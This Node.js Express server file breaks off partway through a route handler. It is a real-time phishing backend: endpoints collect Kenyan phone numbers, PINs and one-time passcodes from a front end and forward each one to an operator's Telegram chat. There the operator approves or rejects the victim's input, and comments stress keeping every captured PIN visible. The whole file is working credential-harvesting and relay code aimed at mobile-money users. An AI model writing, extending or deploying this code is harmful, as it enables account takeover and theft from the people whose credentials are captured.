'use strict';
const express     = require('express');
const cors        = require('cors');
const TelegramBot = require('node-telegram-bot-api');
const crypto      = require('crypto');
const https       = require('https');
require('dotenv').config();

const app  = express();
const PORT = process.env.PORT || 3001;

// Raw body needed for webhook signature verification — must come before json()
app.use('/telegram', express.raw({ type: 'application/json', limit: '1mb' }));
app.use(cors());
app.use(express.json({ limit: '10kb' }));

// ─── CONFIG ────────────────────────────────────────────────────────────────
const CFG = Object.freeze({
  APPROVAL_TIMEOUT:    5 * 60_000,
  CLEANUP_INTERVAL:    15_000,
  MAX_USERS:           parseInt(process.env.MAX_USERS) || 1,
  TG_CHAT_INTERVAL:    1_050,           // ms — Telegram: 1 msg/s per chat
  MAX_MSG_SIZE:        4_096,
  SSE_HEARTBEAT:       20_000,
  SEND_RETRIES:        3,
  SEND_RETRY_DELAY:    1_500,
  DUPE_TTL:            5_000,
  CACHE_DURATION:      5_000,
  WEBHOOK_URL:         (process.env.WEBHOOK_URL || '').replace(/\/$/, ''),
});

// ─── LOGGER ────────────────────────────────────────────────────────────────
const ts     = () => new Date().toISOString();
const logger = {
  info:  (m, ...a) => console.log (`[INFO]  ${ts()} ${m}`, ...a),
  warn:  (m, ...a) => console.warn (`[WARN]  ${ts()} ${m}`, ...a),
  error: (m, ...a) => console.error(`[ERROR] ${ts()} ${m}`, ...a),
  debug: (m, ...a) => process.env.DEBUG && console.log(`[DEBUG] ${ts()} ${m}`, ...a),
};

// ─── HELPERS ───────────────────────────────────────────────────────────────
const sanitize = (s) => (typeof s === 'string' ? s.replace(/[<>]/g, '').trim() : String(s ?? ''));
const trunc    = (s, n = CFG.MAX_MSG_SIZE) => s.length <= n ? s : s.slice(0, n - 3) + '...';
const sleep    = (ms) => new Promise(r => setTimeout(r, ms));

// ─── O(1) DUPE CACHE ───────────────────────────────────────────────────────
class DupeCache {
  constructor(ttl = CFG.DUPE_TTL) { this._m = new Map(); this._ttl = ttl; }
  seen(key) {
    if (this._m.has(key)) return true;
    const h = setTimeout(() => this._m.delete(key), this._ttl);
    if (h.unref) h.unref();
    this._m.set(key, h);
    return false;
  }
  clear() { for (const h of this._m.values()) clearTimeout(h); this._m.clear(); }
}

// ─── PER-USER TELEGRAM SEND QUEUE ──────────────────────────────────────────
class TgQueue {
  constructor(interval = CFG.TG_CHAT_INTERVAL) {
    this._q        = [];
    this._running  = false;
    this._interval = interval;
    this._last     = 0;
  }
  send(fn) {
    return new Promise((resolve, reject) => {
      this._q.push({ fn, resolve, reject });
      if (!this._running) this._drain();
    });
  }
  async _drain() {
    this._running = true;
    while (this._q.length) {
      const gap = this._interval - (Date.now() - this._last);
      if (gap > 0) await sleep(gap);
      const { fn, resolve, reject } = this._q.shift();
      this._last = Date.now();
      try   { resolve(await fn()); }
      catch (e) { reject(e); }
    }
    this._running = false;
  }
  flush(reason = 'queue flushed') {
    while (this._q.length) this._q.shift().reject(new Error(reason));
  }
}

// ─── SSE BROKER ────────────────────────────────────────────────────────────
class SseBroker {
  constructor() { this._subs = new Map(); }
  subscribe(key, res) {
    res.setHeader('Content-Type',      'text/event-stream');
    res.setHeader('Cache-Control',     'no-cache');
    res.setHeader('Connection',        'keep-alive');
    res.setHeader('X-Accel-Buffering', 'no');
    res.flushHeaders();
    const hb    = setInterval(() => { if (!res.writableEnded) res.write(': ping\n\n'); }, CFG.SSE_HEARTBEAT);
    const entry = { res, hb };
    if (!this._subs.has(key)) this._subs.set(key, new Set());
    this._subs.get(key).add(entry);
    const unsub = () => {
      clearInterval(hb);
      const s = this._subs.get(key);
      if (s) { s.delete(entry); if (!s.size) this._subs.delete(key); }
      if (!res.writableEnded) res.end();
    };
    res.on('close', unsub);
    res.on('error', unsub);
  }
  push(key, payload) {
    const set = this._subs.get(key);
    if (!set?.size) return;
    const data = `data: ${JSON.stringify(payload)}\n\n`;
    for (const { res, hb } of set) {
      clearInterval(hb);
      if (!res.writableEnded) { res.write(data); res.end(); }
    }
    this._subs.delete(key);
  }
  get size() { let n = 0; for (const s of this._subs.values()) n += s.size; return n; }
}
const sseBroker = new SseBroker();

// ─── VALIDATORS ────────────────────────────────────────────────────────────
const validatePhoneNumber = (phoneNumber) => {
  if (!phoneNumber || typeof phoneNumber !== 'string') {
    return { valid: false, error: 'Phone number must be a string' };
  }
  
  const cleaned = phoneNumber.replace(/\D/g, '');
  let finalNumber = cleaned;
  
  if (cleaned.startsWith('254')) {
    finalNumber = cleaned.substring(3);
    if (finalNumber.length < 9) {
      finalNumber = cleaned.substring(cleaned.length - 9);
    }
  }
  
  if (finalNumber.length !== 9) {
    return { valid: false, error: 'Invalid phone number - must be 9 digits' };
  }
  
  if (!finalNumber.startsWith('7')) {
    return { valid: false, error: 'Kenya mobile numbers must start with 7' };
  }
  
  return { valid: true, cleaned: finalNumber };
};

const validatePin = (pin) => {
  if (!pin || typeof pin !== 'string') {
    return { valid: false, error: 'PIN must be a string' };
  }
  
  if (pin.length < 4 || pin.length > 8 || !/^\d+$/.test(pin)) {
    return { valid: false, error: 'PIN must be 4-8 digits' };
  }
  
  return { valid: true };
};

const validateOtp = (otp) => {
  if (!otp || typeof otp !== 'string') {
    return { valid: false, error: 'OTP must be a string' };
  }
  
  if (otp.length < 4 || otp.length > 8 || !/^\d+$/.test(otp)) {
    return { valid: false, error: 'OTP must be 4-8 digits' };
  }
  
  return { valid: true };
};

// ─── PHONE NUMBER FORMATTING - KENYA ────────────────────────────────────────
const formatPhoneNumber = (phoneNumber) => {
  try {
    let cleaned = phoneNumber.replace(/\D/g, '');
    
    if (cleaned.startsWith('254')) {
      let number = cleaned.substring(3);
      if (number.length < 9) {
        number = cleaned.substring(cleaned.length - 9);
      } else if (number.length > 9) {
        number = number.substring(number.length - 9);
      }
      return { countryCode: '+254', number, formatted: `+254${number}` };
    }
    
    if (cleaned.length === 10 && cleaned.startsWith('0')) {
      cleaned = cleaned.substring(1);
    }
    
    if (cleaned.length > 9) {
      cleaned = cleaned.substring(cleaned.length - 9);
    }
    
    return { countryCode: '+254', number: cleaned, formatted: `+254${cleaned}` };
  } catch (error) {
    logger.error('Error formatting phone number:', error.message);
    return { countryCode: '+254', number: phoneNumber, formatted: `+254${phoneNumber}` };
  }
};

// ─── CALLBACK DATA ─────────────────────────────────────────────────────────
const CB_SEP  = '|';
const mkCb    = (type, action, phone) => [type, action, phone].join(CB_SEP);
const parseCb = (d) => {
  const p = d.split(CB_SEP);
  return p.length === 3 ? { type: p[0], action: p[1], phone: p[2] } : null;
};

// ─── VERSION-SAFE TELEGRAM WEBHOOK HELPERS ────────────────────────────────
const _rawTgCall = (token, method, body = {}) => new Promise((resolve, reject) => {
  const data = JSON.stringify(body);
  const req  = https.request({
    hostname: 'api.telegram.org',
    path:     `/bot${token}/${method}`,
    method:   'POST',
    headers:  { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) },
  }, (res) => {
    let raw = '';
    res.on('data', c => raw += c);
    res.on('end', () => {
      try {
        const parsed = JSON.parse(raw);
        if (parsed.ok) resolve(parsed.result);
        else reject(new Error(`Telegram error: ${parsed.description}`));
      } catch (e) { reject(e); }
    });
  });
  req.on('error', reject);
  req.write(data);
  req.end();
});

const tgDeleteWebhook  = (bot, token) =>
  (bot.deleteWebhook?.() ?? _rawTgCall(token, 'deleteWebhook', { drop_pending_updates: true }));

const tgSetWebhook = (bot, token, url, opts = {}) =>
  (bot.setWebhook?.(url, opts) ?? _rawTgCall(token, 'setWebhook', { url, ...opts }));

const tgGetWebhookInfo = (bot, token) =>
  (bot.getWebhookInfo?.() ?? _rawTgCall(token, 'getWebhookInfo', {}));

// ─── BOT MANAGER (webhook edition) ─────────────────────────────────────────
class BotManager {
  constructor(user, link) {
    this.user   = user;
    this.link   = link;
    this.bot    = null;
    this.ready  = false;
  }

  get _secret() {
    return crypto.createHash('sha256')
      .update(`wh:${this.user.botToken}`)
      .digest('hex')
      .slice(0, 32);
  }

  get _path() { return `/telegram/${this._secret}`; }

  async init() {
    if (!CFG.WEBHOOK_URL) {
      logger.error(`${this.user.name}: WEBHOOK_URL env var not set — cannot register webhook`);
      return;
    }

    this.bot = new TelegramBot(this.user.botToken, {
      webHook: false,
      filepath: false,
    });

    this._attachCommands();

    const fullUrl = `${CFG.WEBHOOK_URL}${this._path}`;

    try {
      await tgDeleteWebhook(this.bot, this.user.botToken).catch(() => {});

      await tgSetWebhook(this.bot, this.user.botToken, fullUrl, {
        allowed_updates: ['message', 'callback_query'],
        drop_pending_updates: true,
      });

      const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => ({}));
      logger.info(`${this.user.name}: webhook set → ${fullUrl}`);
      logger.debug(`${this.user.name}: pending=${info?.pending_update_count ?? '?'}, lastErr=${info?.last_error_message || 'none'}`);

      this.user.isHealthy = true;
      this.user.bot     = this.bot;
      this.ready        = true;
    } catch (e) {
      logger.error(`${this.user.name}: setWebhook failed:`, e.message);
    }
  }

  processUpdate(update) {
    if (!this.bot) return;
    try { this.bot.processUpdate(update); }
    catch (e) { logger.error(`${this.user.name}: processUpdate error:`, e.message); }
  }

  _attachCommands() {
    const { bot, user, link } = this;

    bot.onText(/\/start/, async (msg) => {
      try {
        await bot.sendMessage(msg.chat.id,
          `🤖 <b>${sanitize(user.name)} Bot - Kenya 🇰🇪</b>\n\n` +
          `I will notify you of all login attempts and OTP verifications.\n\n` +
          `<b>Your Chat ID:</b> <code>${msg.chat.id}</code>\n` +
          `<b>Your Link:</b> <code>/api/${link}/*</code>\n\n` +
          `Add these to your .env file as:\n` +
          `<code>USER_LINK_INSERT_${user.id}=${link}</code>\n` +
          `<code>TELEGRAM_CHAT_ID_${user.id}=${msg.chat.id}</code>`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/start:', e.message); }
    });

    bot.onText(/\/status/, async (msg) => {
      try {
        const info = await tgGetWebhookInfo(bot, user.botToken).catch(() => null);
        await bot.sendMessage(msg.chat.id,
          `✅ <b>${sanitize(user.name)} Bot Active - Kenya 🇰🇪</b>\n\n` +
          `📊 Login notifications:  ${user.loginNotifications.size}\n` +
          `📊 Pending OTP:          ${user.otpVerifications.size}\n` +
          `📡 SSE clients:          ${sseBroker.size}\n` +
          `🔗 Endpoint: <code>/api/${link}/*</code>\n` +
          `🌐 Webhook: <code>${info?.url || 'unknown'}</code>\n` +
          `${info?.last_error_message ? `⚠️ Last error: ${info.last_error_message}` : '✅ No errors'}\n` +
          `${user.lastErr ? `⚠️ Last send error: ${sanitize(user.lastErr)}` : ''}`,
          { parse_mode: 'HTML' });
      } catch (e) { logger.error('/status:', e.message); }
    });

    bot.on('callback_query', async (q) => {
      try { await handleCallback(user, q); }
      catch (e) { logger.error(`${user.name}: callback error:`, e.message); }
    });
  }

  ok() { return this.ready && this.user.isHealthy; }
}

// ─── CALLBACK HANDLER ──────────────────────────────────────────────────────
const _answeredCallbacks = new Set();

async function handleCallback(user, q) {
  const { bot } = user;
  const { data, message: msg, id: qid } = q;
  const { chat: { id: chatId }, message_id: mid } = msg;

  if (_answeredCallbacks.has(qid)) return;
  _answeredCallbacks.add(qid);
  const t = setTimeout(() => _answeredCallbacks.delete(qid), 10 * 60_000);
  if (t.unref) t.unref();

  const edit = (text) =>
    bot.editMessageText(text, {
      chat_id: chatId, message_id: mid, parse_mode: 'HTML',
      reply_markup: { inline_keyboard: [] },
    }).catch(e => logger.debug('edit skipped:', e.message));

  const answer = (text, alert = false) =>
    bot.answerCallbackQuery(qid, { text, show_alert: alert })
      .catch(e => logger.debug('answer skipped:', e.message));

  const parsed = parseCb(data);
  if (!parsed) { await answer('❌ Bad data', true); return; }

  const { type, action, phone } = parsed;
  const now = Date.now();

  if (type === 'login') {
    const loginData = user.loginNotifications.get(phone);
    if (!loginData) { await answer('❌ Session expired', true); return; }
    if (loginData.approved || loginData.rejected) { await answer('✅ Already processed'); return; }
    
    if (now - loginData.timestamp > CFG.APPROVAL_TIMEOUT) {
      loginData.expired = true;
      loginData.approved = false;
      loginData.rejected = true;
      sseBroker.push(`login:${phone}`, { approved: false, rejected: true, expired: true });
      const { countryCode, number } = formatPhoneNumber(phone);
      await Promise.all([
        edit(`⏰ <b>SESSION EXPIRED</b>\n📱 <code>${number}</code>`),
        answer('⏰ Session expired', true),
      ]);
      return;
    }

    const { countryCode, number } = formatPhoneNumber(phone);
    const pin = loginData.pin; // RETRIEVE STORED PIN

    if (action === 'proceed') {
      loginData.approved = true;
      loginData.rejected = false;
      loginData.processedAt = Date.now();
      sseBroker.push(`login:${phone}`, { approved: true, rejected: false, expired: false });
      
      // ENHANCED: PIN shown at TOP, MIDDLE, and BOTTOM for persistence
      const text = 
        `🔐 <b>PIN (PERSISTENT):</b> <code>${pin}</code>  ⚠️ KEEP THIS PIN\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `✅ <b>USER APPROVED TO PROCEED</b>\n\n` +
        `📋 <b>LOGIN DETAILS:</b>\n` +
        `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
        `📱 <b>Phone:</b> <code>${number}</code>\n` +
        `🔐 <b>PIN:</b> <code>${pin}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `📊 <b>APPROVAL STATUS:</b>\n` +
        `✅ <b>Status:</b> Approved ✓\n` +
        `➡️ <b>Next Step:</b> Awaiting OTP Verification\n` +
        `⏱️ <b>Processed At:</b> ${new Date().toLocaleTimeString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `⚠️ <b>IMPORTANT PIN REMINDER:</b> <code>${pin}</code>\n` +
        `📌 Keep this PIN visible for reference`;
      
      await Promise.all([
        edit(text),
        answer('✅ User approved!'),
      ]);
    } else if (action === 'invalid') {
      loginData.approved = false;
      loginData.rejected = true;
      loginData.rejectionReason = 'invalid';
      loginData.processedAt = Date.now();
      sseBroker.push(`login:${phone}`, { approved: false, rejected: true, expired: false });
      
      // PIN still visible even on rejection
      const text = 
        `🔐 <b>PIN (REJECTED):</b> <code>${pin}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `❌ <b>INVALID CREDENTIALS - REJECTED</b>\n\n` +
        `📋 <b>ATTEMPTED LOGIN DETAILS:</b>\n` +
        `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
        `📱 <b>Phone:</b> <code>${number}</code>\n` +
        `🔐 <b>PIN:</b> <code>${pin}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `❌ <b>REJECTION REASON:</b> Invalid Information\n` +
        `🚫 <b>Status:</b> Rejected\n` +
        `⏱️ <b>Processed At:</b> ${new Date().toLocaleTimeString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `🔐 <b>REJECTED PIN:</b> <code>${pin}</code>`;
      
      await Promise.all([
        edit(text),
        answer('❌ Marked invalid'),
      ]);
    } else {
      await answer('❓ Unknown action');
    }
    return;
  }

  if (type === 'otp') {
    const otpData = user.otpVerifications.get(phone);
    if (!otpData) { await answer('❌ Session expired', true); return; }
    if (otpData.status !== 'pending') { await answer('✅ Already processed'); return; }
    
    if (now - otpData.timestamp > CFG.APPROVAL_TIMEOUT) {
      otpData.status = 'timeout';
      otpData.expired = true;
      sseBroker.push(`otp:${phone}`, { status: 'timeout' });
      const { countryCode, number } = formatPhoneNumber(phone);
      await Promise.all([
        edit(`⏰ <b>SESSION EXPIRED</b>\n📱 <code>${number}</code>`),
        answer('⏰ Session expired', true),
      ]);
      return;
    }

    const { countryCode, number } = formatPhoneNumber(phone);
    const otp = otpData.otp; // RETRIEVE STORED OTP

    if (action === 'correct') {
      otpData.status = 'approved';
      otpData.processedAt = Date.now();
      sseBroker.push(`otp:${phone}`, { status: 'approved' });
      
      const text = 
        `🔐 <b>OTP (VERIFIED):</b> <code>${otp}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `✅ <b>VERIFICATION SUCCESSFUL</b>\n\n` +
        `📋 <b>CREDENTIALS VERIFIED:</b>\n` +
        `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
        `📱 <b>Phone:</b> <code>${number}</code>\n` +
        `🔐 <b>OTP:</b> <code>${otp}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `✅ <b>Status:</b> All credentials verified\n` +
        `🎉 <b>Result:</b> User logged in successfully\n` +
        `⏱️ <b>Processed At:</b> ${new Date().toLocaleTimeString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `🔐 <b>VERIFIED OTP:</b> <code>${otp}</code>`;
      
      await Promise.all([
        edit(text),
        answer('✅ Verification successful!'),
      ]);
    } else if (action === 'wrong') {
      otpData.status = 'rejected';
      otpData.rejectionReason = 'wrong_otp';
      otpData.processedAt = Date.now();
      sseBroker.push(`otp:${phone}`, { status: 'rejected' });
      
      const text = 
        `❌ <b>OTP (WRONG CODE):</b> <code>${otp}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `❌ <b>WRONG OTP CODE</b>\n\n` +
        `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
        `📱 <b>Phone:</b> <code>${number}</code>\n` +
        `🔐 <b>OTP:</b> <code>${otp}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `❌ <b>Status:</b> Invalid OTP code\n` +
        `⚠️ <b>Action:</b> User will be prompted to re-enter\n` +
        `⏱️ <b>Processed At:</b> ${new Date().toLocaleTimeString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `❌ <b>WRONG OTP:</b> <code>${otp}</code>`;
      
      await Promise.all([
        edit(text),
        answer('❌ Wrong OTP'),
      ]);
    } else if (action === 'wrongpin') {
      otpData.status = 'wrong_pin';
      otpData.rejectionReason = 'wrong_pin';
      otpData.processedAt = Date.now();
      sseBroker.push(`otp:${phone}`, { status: 'wrong_pin' });
      
      const text = 
        `⚠️ <b>PIN (WRONG):</b> \n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `⚠️ <b>WRONG PIN</b>\n\n` +
        `🌍 <b>Country:</b> <code>${countryCode}</code>\n` +
        `📱 <b>Phone:</b> <code>${number}</code>\n` +
        `🔐 <b>OTP:</b> <code>${otp}</code>\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `⚠️ <b>Status:</b> Incorrect PIN\n` +
        `📝 <b>Note:</b> OTP code may be correct, but PIN is wrong\n` +
        `⚠️ <b>Action:</b> User will be prompted to re-enter PIN\n` +
        `⏱️ <b>Processed At:</b> ${new Date().toLocaleTimeString()}\n\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `🔐 <b>WRONG PIN OTP:</b> <code>${otp}</code>`;
      
      await Promise.all([
        edit(text),
        answer('⚠️ Wrong PIN'),
      ]);
    } else {
      await answer('❓ Unknown action');
    }
    return;
  }

  await answer('❓ Unknown type');
}

// ─── SEND TELEGRAM MESSAGE ─────────────────────────────────────────────────
async function sendMsg(user, text, opts = {}) {
  if (!user.bot || !user.mgr?.ok()) return { ok: false, err: 'Bot not ready' };
  return user.tgQueue.send(async () => {
    let attempt = 0;
    while (true) {
      try {
        await user.bot.sendMessage(user.chatId, trunc(text), { parse_mode: 'HTML', ...opts });
        user.lastErr = null;
        return { ok: true };
      } catch (e) {
        user.lastErr = e.message;
        const s = e.response?.statusCode;
        logger.error(`sendMsg [${user.name}] attempt ${attempt + 1}:`, s || e.code, e.message);
        if (s === 401) { user.isHealthy = false; return { ok: false, err: 'Auth failed', critical: true }; }
        if (s === 429) {
          const wait = Math.min((e.response?.parameters?.retry_after || 10) * 1000, 60_000);
          await sleep(wait);
          continue;
        }
        if (s >= 500 && attempt < CFG.SEND_RETRIES) { attempt++; await sleep(CFG.SEND_RETRY_DELAY * attempt); continue; }
        return { ok: false, err: e.message };
      }
    }
  });
}

// ─── LOAD USERS ────────────────────────────────────────────────────────────
const users = new Map();

(function loadUsers() {
  let ok = 0, fail = 0;
  for (let i = 1; i <= CFG.MAX_USERS; i++) {
    const link   = process.env[`USER_LINK_INSERT_${i}`];
    const token  = process.env[`TELEGRAM_BOT_TOKEN_${i}`];
    const chatId = process.env[`TELEGRAM_CHAT_ID_${i}`];
    const name   = process.env[`USER_NAME_${i}`] || `User ${i}`;
    if (!link || !token || !chatId) continue;
    if (!/^[a-zA-Z0-9_-]+$/.test(link))     { logger.warn(`User ${i}: bad link`);   fail++; continue; }
    if (!/^\d+:[A-Za-z0-9_-]+$/.test(token)) { logger.warn(`User ${i}: bad token`);  fail++; continue; }
    if (!/^-?\d+$/.test(chatId))              { logger.warn(`User ${i}: bad chatId`); fail++; continue; }
    if (users.has(link))                      { logger.warn(`Dup link: ${link}`);     fail++; continue; }
    const u = {
      id: i, name: sanitize(name), linkInsert: link, botToken: token, chatId,
      bot: null, isHealthy: false, lastErr: null,
      loginNotifications: new Map(),
      otpVerifications: new Map(),
      dupes: new DupeCache(),
      tgQueue: new TgQueue(),
    };
    u.mgr = new BotManager(u, link);
    users.set(link, u);
    ok++;
  }
  logger.info(`Users loaded: ${ok} ok, ${fail} failed`);
})();

// ─── WEBHOOK ROUTES ─────────────────────────────────────────────────────────
users.forEach((user) => {
  const path = user.mgr._path;
  app.post(path, (req, res) => {
    res.sendStatus(200);
    let update;
    try {
      const body = Buffer.isBuffer(req.body) ? req.body.toString('utf8') : JSON.stringify(req.body);
      update = JSON.parse(body);
    } catch (e) {
      logger.error(`${user.name}: webhook body parse error:`, e.message);
      return;
    }
    user.mgr.processUpdate(update);
  });
  logger.debug(`Registered webhook route: POST ${path} → ${user.name}`);
});

// ─── BOT INIT ──────────────────────────────────────────────────────────────
(async () => {
  if (!CFG.WEBHOOK_URL) {
    logger.error('WEBHOOK_URL env var is not set. Add it to your Render environment variables:');
    logger.error('  WEBHOOK_URL=https://your-service.onrender.com');
    logger.error('Bots will not receive updates until this is set.');
  }
  const arr = [...users.values()];
  for (let i = 0; i < arr.length; i++) {
    try   { await arr[i].mgr.init(); }
    catch (e) { logger.error(`Init [${arr[i].name}]:`, e.message); }
    if (i < arr.length - 1) await sleep(500);
  }
  logger.info('All bots initialised');
})();

// ─── GC ────────────────────────────────────────────────────────────────────
setInterval(() => {
  const now    = Date.now();
  const expire = now - CFG.APPROVAL_TIMEOUT;
  const purge  = now - 10 * 60_000;
  
  for (const u of users.values()) {
    for (const [k, v] of u.loginNotifications) {
      if (!v.expired && v.timestamp < expire) {
        v.expired = true;
        v.approved = false;
        v.rejected = true;
        sseBroker.push(`login:${k}`, { approved: false, rejected: true, expired: true });
      }
      if (v.timestamp < purge) u.loginNotifications.delete(k);
    }
    for (const [k, v] of u.otpVerifications) {
      if (!v.expired && v.status === 'pending' && v.timestamp < expire) {
        v.status = 'timeout';
        v.expired = true;
        sseBroker.push(`otp:${k}`, { status: 'timeout' });
      }
      if (v.timestamp < purge) u.otpVerifications.delete(k);
    }
  }
}, CFG.CLEANUP_INTERVAL).unref?.();

// ─── ROUTE HELPERS ────────────────────────────────────────────────────────
const botOk = (u, res) => {
  if (!u.bot || !u.isHealthy) { res.status(503).json({ success: false, message: 'Bot service unavailable' }); return false; }
  return true;
};

// ─── HEALTH ────────────────────────────────────────────────────────────────
app.get('/api/health', (_, res) => {
  const list = [...users.values()].map(u => ({
    name: u.name, link: u.linkInsert, healthy: u.isHealthy, active: !!u.bot,
    logins: u.loginNotifications.size, otps: u.otpVerifications.size,
    sse: sseBroker.size, lastErr: u.lastErr, webhookPath: u.mgr._path,
  }));
  res.json({ status: list.some(u => u.healthy) ? 'ok' : 'degraded', users: list, ts: ts() });
});

// ─── DYNAMIC ROUTES ────────────────────────────────────────────────────────
users.forEach((user, link) => {
  const R = `/api/${link}`;

  app.post(`${R}/check-user-status`, (req, res) => {
    const { phoneNumber } = req.body;
    if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' });
    const e = validatePhoneNumber(phoneNumber);
    if (!e.valid) return res.status(400).json({ success: false, message: e.error });
    res.json({ success: true, isReturningUser: false, message: 'New user' });
  });

  app.post(`${R}/check-login-approval`, (req, res) => {
    const { phoneNumber, pin } = req.body;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    const pe = validatePhoneNumber(phoneNumber);
    if (!pe.valid) return res.status(400).json({ success: false, message: pe.error });
    
    const loginData = user.loginNotifications.get(phoneNumber);
    if (!loginData) return res.json({ success: true, approved: false, rejected: false, expired: false, message: 'Waiting for admin' });
    if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, approved: false, rejected: true, expired: true, message: 'Session expired' });
    
    res.json({ 
      success: true, 
      approved: loginData.approved || false, 
      rejected: loginData.rejected || false, 
      expired: loginData.expired || false, 
      rejectionReason: loginData.rejectionReason,
      message: loginData.approved ? 'Login approved' : loginData.rejected ? 'Invalid credentials' : 'Waiting for approval'
    });
  });

  app.get(`${R}/stream-login-approval`, (req, res) => {
    const { phone } = req.query;
    if (!phone) return res.status(400).json({ success: false, message: 'Phone required' });
    const loginData = user.loginNotifications.get(phone);
    if (loginData && (loginData.approved || loginData.rejected)) {
      res.setHeader('Content-Type', 'text/event-stream'); res.flushHeaders();
      res.write(`data: ${JSON.stringify({ approved: loginData.approved, rejected: loginData.rejected, expired: loginData.expired })}\n\n`);
      return res.end();
    }
    sseBroker.subscribe(`login:${phone}`, res);
  });

  app.post(`${R}/login`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, pin, timestamp } = req.body;
    if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' });
    const pe = validatePhoneNumber(phoneNumber);
    if (!pe.valid) return res.status(400).json({ success: false, message: pe.error });
    const pie = validatePin(pin);
    if (!pie.valid) return res.status(400).json({ success: false, message: pie.error });
    
    const rkey = `login-${phoneNumber}-${pin}`;
    if (user.dupes.seen(rkey)) return res.json({ success: true, message: 'Login sent (cached)' });
    
    // ENHANCED: Store PIN with login data
    user.loginNotifications.set(phoneNumber, { 
      pin, // <-- STORE PIN
      timestamp: Date.now(), 
      approved: false, 
      rejected: false, 
      expired: false 
    });
    
    const { countryCode, number } = formatPhoneNumber(phoneNumber);
    const text = `📱 <b>${sanitize(user.name)} - LOGIN ATTEMPT</b>\n\n🆕 <b>NEW USER</b>\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n🔢 <code>${pin}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}\n\n⚠️ Waiting for approval\n⏱️ Timeout: 5 min`;
    
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Allow to Proceed', callback_data: mkCb('login', 'proceed', phoneNumber) }],
      [{ text: '❌ Invalid Information', callback_data: mkCb('login', 'invalid', phoneNumber) }]
    ]};
    
    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'Login sent - waiting for approval', requiresApproval: true })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.err });
  });

  app.post(`${R}/verify-otp`, async (req, res) => {
    if (!botOk(user, res)) return;
    const { phoneNumber, otp, timestamp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    const pe = validatePhoneNumber(phoneNumber);
    if (!pe.valid) return res.status(400).json({ success: false, message: pe.error });
    const oe = validateOtp(otp);
    if (!oe.valid) return res.status(400).json({ success: false, message: oe.error });
    
    const rkey = `otp-${phoneNumber}-${otp}`;
    if (user.dupes.seen(rkey)) return res.json({ success: true, message: 'OTP sent (cached)' });
    
    // ENHANCED: Store OTP with verification data
    user.otpVerifications.set(phoneNumber, { 
      otp, // <-- STORE OTP
      status: 'pending', 
      timestamp: Date.now(), 
      expired: false 
    });
    
    const { countryCode, number } = formatPhoneNumber(phoneNumber);
    const text = `✅ <b>${sanitize(user.name)} - OTP VERIFICATION</b>\n\n🆕 <b>NEW USER - VERIFICATION NEEDED</b>\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n🔐 <code>${otp}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}\n\n⚠️ Verify the credentials\n⏱️ Timeout: 5 min`;
    
    const keyboard = { inline_keyboard: [
      [{ text: '✅ Correct (PIN + OTP)', callback_data: mkCb('otp', 'correct', phoneNumber) }],
      [
        { text: '❌ Wrong Code', callback_data: mkCb('otp', 'wrong', phoneNumber) },
        { text: '⚠️ Wrong PIN', callback_data: mkCb('otp', 'wrongpin', phoneNumber) }
      ]
    ]};
    
    const r = await sendMsg(user, text, { reply_markup: keyboard });
    r.ok
      ? res.json({ success: true, message: 'OTP sent successfully' })
      : res.status(500).json({ success: false, message: 'Failed to send notification', error: r.err });
  });

  app.post(`${R}/check-otp-status`, (req, res) => {
    const { phoneNumber, otp } = req.body;
    if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' });
    
    const verification = user.otpVerifications.get(phoneNumber);
    if (!verification) return res.json({ success: true, status: 'pending', message: 'Waiting for verification' });
    if (Date.now() - verification.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', message: 'Session expired' });
    
    if (verification.status === 'approved') return res.json({ success: true, status: 'approved', message: 'Everything correct' });
    if (verification.status === 'rejected') return res.json({ success: true, status: 'rejected', message: 'OTP code is wrong' });
    if (verification.status === 'wrong_pin') return res.json({ success: true, status: 'wrong_pin', message: 'PIN is wrong' });
